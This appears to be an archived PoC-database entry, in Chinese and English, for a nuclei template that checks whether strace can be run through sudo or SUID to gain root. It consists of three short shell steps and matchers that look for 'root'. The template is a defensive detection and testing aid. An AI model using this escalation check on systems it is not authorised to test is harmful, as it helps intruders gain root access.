---
title: 'privesc-strace: strace - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: strace
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-strace.yaml
biupoc_url: https://poc.biu.life/ti/c1UD5G7YfIYuQ2EDf7iQLN_r9l7Oq6Nd33rqh_eMmW3czQ_uhZrJFN4FgbYr2lfk6yXLirW53sCB95vkvdyK
references:
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/strace.html
- https://gtfobins.org/gtfobins/strace/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-strace.yaml
- https://tryhackme.com/room/linuxprivesc
- https://notes.cavementech.com/pentesting-quick-reference/privilege-escalation/linux-priv-esc
- https://medium.com/@tinopreter/linux-privesc-3-exploiting-suid-binaries-72ec5460c6a
- https://github.com/swisskyrepo/InternalAllTheThings/blob/main/docs/redteam/escalation/linux-privilege-escalation.md
---

# privesc-strace: strace - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/c1UD5G7YfIYuQ2EDf7iQLN_r9l7Oq6Nd33rqh_eMmW3czQ_uhZrJFN4FgbYr2lfk6yXLirW53sCB95vkvdyK) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：strace
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

strace is a diagnostic, debugging, and instructional utility for Linux. It is used to monitor the system calls and signals that a program receives, allowing users to trace and analyze its interactions with the kernel.

## PoC

```yaml
id: privesc-strace

info:
  name: strace - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    strace is a diagnostic, debugging, and instructional utility for Linux. It is used to monitor the system calls and signals that a program receives, allowing users to trace and analyze its interactions with the kernel.
  reference:
    - https://gtfobins.github.io/gtfobins/strace/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,strace,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      strace -o /dev/null whoami

  - engine:
      - sh
      - bash
    source: |
      sudo strace -o /dev/null whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a00483046022100b2f29c4110e6326a53b2a08ff54e03c735ea900b6119fd1496c8e226903e3f59022100c9f434d8ac041c8939c163fe7dcfc253d872aa86f7a38bda739bb672982df616:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-strace-strace-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-strace-strace-privilege-escalation.yaml)


## 参考链接

- https://ihsansencan.github.io/privilege-escalation/linux/binaries/strace.html
- https://gtfobins.org/gtfobins/strace/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-strace.yaml
- https://tryhackme.com/room/linuxprivesc
- https://notes.cavementech.com/pentesting-quick-reference/privilege-escalation/linux-priv-esc
- https://medium.com/@tinopreter/linux-privesc-3-exploiting-suid-binaries-72ec5460c6a
- https://github.com/swisskyrepo/InternalAllTheThings/blob/main/docs/redteam/escalation/linux-privilege-escalation.md
